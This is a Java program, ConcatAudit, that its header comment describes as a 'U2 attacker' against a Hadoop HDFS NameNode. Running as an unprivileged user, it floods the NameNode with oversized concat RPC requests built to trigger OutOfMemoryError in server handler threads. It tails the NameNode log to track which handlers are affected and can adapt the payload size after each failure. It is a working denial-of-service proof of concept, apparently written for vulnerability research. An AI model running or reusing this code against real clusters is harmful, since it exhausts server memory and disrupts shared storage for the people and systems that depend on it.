import java.io.*;
import java.net.URI;
import java.util.*;
import java.util.regex.*;
import org.apache.hadoop.conf.Configuration;
import org.apache.hadoop.fs.FileSystem;
import org.apache.hadoop.hdfs.DistributedFileSystem;
import org.apache.hadoop.hdfs.protocol.proto.ClientNamenodeProtocolProtos.ConcatRequestProto;
import org.apache.hadoop.ipc.RemoteException;

/** U2 attacker: sequential concat(target, srcs) calls as HADOOP_USER_NAME (mallory).
 *  Each source = "/" + (len-1) x char; E = floor((W-256)/(len+2)). One call outstanding.
 *  Options: --uri --target --char 1|a --len 126 --wire W --calls N --gap 2 --after-oom 5
 *  --greedy --stop-fat K (stop once K distinct handlers served an ACE; 0 = off) --nnlog <NameNode .log>
 *  Prints one JSON line per call. */
public class ConcatAudit {
  static Map<String,String> a = new HashMap<>();
  static String opt(String k, String d) { return a.getOrDefault(k, d); }
  static long nnOff = 0;
  static final Pattern H = Pattern.compile("IPC Server handler (\\d+) on default port \\d+, call (Call#\\d+) .*ClientProtocol\\.concat from");
  /** new NameNode log lines naming the serving handler of a concat call: list of "handler:call:kind" */
  static List<String> handlers(String path) {
    List<String> out = new ArrayList<>();
    if (path == null) return out;
    try (RandomAccessFile f = new RandomAccessFile(path, "r")) {
      f.seek(nnOff); String l;
      while ((l = f.readLine()) != null) {
        Matcher m = H.matcher(l);
        if (m.find()) {
          String kind = l.contains("OutOfMemoryError") ? "OOM" : l.contains("AccessControlException") ? "ACE"
              : l.contains("FileNotFoundException") ? "FNF" : l.contains(" WARN ") ? "WARN" : "OTHER";
          out.add(m.group(1) + ":" + m.group(2) + ":" + kind);
        }
      }
      nnOff = f.getFilePointer();
    } catch (IOException e) { out.add("logerr:" + e); }
    return out;
  }
  static String js(String s) { return s.replace("\\", "\\\\").replace("\"", "\\\"").replaceAll("[\\x00-\\x1f]", " "); }

  public static void main(String[] args) throws Exception {
    for (int i = 0; i + 1 < args.length; i += 2) a.put(args[i], args[i + 1]);
    for (String s : args) if (s.equals("--greedy")) a.put("--greedy", "1");
    String uri = opt("--uri", null), target = opt("--target", "/");
    char c = opt("--char", "1").equals("a") ? 'a' : (char) 1;
    int len = Integer.parseInt(opt("--len", "126"));
    long W = Long.parseLong(opt("--wire", "16777216"));
    int calls = Integer.parseInt(opt("--calls", "15")), afterOom = Integer.parseInt(opt("--after-oom", "5"));
    double gap = Double.parseDouble(opt("--gap", "2"));
    boolean greedy = a.containsKey("--greedy");
    int stopFat = Integer.parseInt(opt("--stop-fat", "0"));
    String nnlog = opt("--nnlog", null);
    if (nnlog != null) nnOff = new File(nnlog).length();

    char[] nm = new char[len]; Arrays.fill(nm, c); nm[0] = '/';
    String name = new String(nm);
    int E = (int) ((W - 256) / (len + 2));
    String[] srcs = new String[E]; Arrays.fill(srcs, name);
    Configuration conf = new Configuration();
    conf.setInt("ipc.client.rpc-timeout.ms", 600000);
    DistributedFileSystem dfs = (DistributedFileSystem) FileSystem.get(new URI(uri), conf);
    Set<String> fat = new TreeSet<>();
    int oomSeen = 0, firstOom = -1;
    for (int i = 1; i <= calls; i++) {
      long ser = ConcatRequestProto.newBuilder().setTrg(target).addAllSrcs(Arrays.asList(srcs)).build().getSerializedSize();
      if (ser > W - 128) { System.out.println("{\"refuse\":true,\"ser\":" + ser + ",\"W\":" + W + "}"); System.exit(4); }
      long t0 = System.currentTimeMillis(); String cls, msg;
      try { dfs.getClient().concat(target, srcs); cls = "OK"; msg = ""; }
      catch (RemoteException re) { cls = re.getClassName(); msg = String.valueOf(re.getMessage()); }
      catch (Throwable e) { cls = e.getClass().getName(); msg = String.valueOf(e.getMessage()); }
      long t1 = System.currentTimeMillis();
      Thread.sleep(300);
      List<String> h = handlers(nnlog);
      boolean oom = cls.contains("OutOfMemoryError") || msg.contains("OutOfMemoryError");
      if (cls.endsWith("AccessControlException")) for (String x : h) if (x.endsWith(":ACE")) fat.add(x.split(":")[0]);
      if (msg.length() > 200) msg = msg.substring(0, 200);
      System.out.println("{\"i\":" + i + ",\"send\":" + t0 + ",\"reply\":" + t1 + ",\"ms\":" + (t1 - t0) + ",\"W\":" + W
          + ",\"E\":" + E + ",\"ser\":" + ser + ",\"cls\":\"" + js(cls) + "\",\"oom\":" + oom + ",\"handlers\":\"" + js(String.join(",", h))
          + "\",\"fat\":\"" + String.join(",", fat) + "\",\"nfat\":" + fat.size() + ",\"msg\":\"" + js(msg) + "\"}");
      System.out.flush();
      if (oom) {
        oomSeen++;
        if (greedy) {
          W /= 2; if (W < 1048576) break;
          E = (int) ((W - 256) / (len + 2)); srcs = Arrays.copyOf(srcs, E);
        }
      }
      if (oom && firstOom < 0) firstOom = i;
      if (!greedy && firstOom > 0 && i - firstOom >= afterOom) break;
      if (stopFat > 0 && fat.size() >= stopFat) break;
      Thread.sleep((long) (gap * 1000));
    }
    System.out.println("{\"done\":true,\"fat\":\"" + String.join(",", fat) + "\",\"oomReplies\":" + oomSeen + "}");
    System.exit(0);
  }
}
